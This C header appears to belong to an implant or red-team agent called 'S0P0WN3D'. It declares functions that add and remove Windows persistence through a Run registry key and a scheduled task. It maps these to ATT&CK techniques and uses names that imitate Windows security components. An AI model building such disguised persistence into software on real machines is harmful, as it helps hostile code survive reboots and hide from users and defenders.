/*
 * persist.h — Persistence Mechanisms (M4)
 *
 * - Run key (HKCU\Software\Microsoft\Windows\CurrentVersion\Run)
 * - Scheduled Task (schtasks.exe)
 *
 * ATT&CK: T1547.001 (Boot/Logon Autostart: Registry Run Keys)
 *         T1053.005 (Scheduled Task)
 */

#ifndef S0P0WN3D_PERSIST_H
#define S0P0WN3D_PERSIST_H

#include <windows.h>

#define PERSIST_REG_KEY    "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
#define PERSIST_REG_VALUE  "WindowsSecurityHealth"
#define PERSIST_TASK_NAME  "WindowsSecurityHealthCheck"
#define WATCHDOG_SERVICE_NAME "S0P0WN3DWatcher"

/*
 * Enable persistence: Run key + Scheduled Task.
 * agent_path: full path to the agent executable.
 * Returns 0 if both succeed, -1 if partial, -2 if both fail.
 */
int persist_enable(const char *agent_path);

/*
 * Disable persistence: remove Run key + Scheduled Task.
 * Returns 0 on success, -1 on partial failure.
 */
int persist_disable(void);

/*
 * Check persistence status.
 * Returns bitmask: 1 = Run key, 2 = Scheduled Task.
 */
int persist_status(void);

#endif /* S0P0WN3D_PERSIST_H */
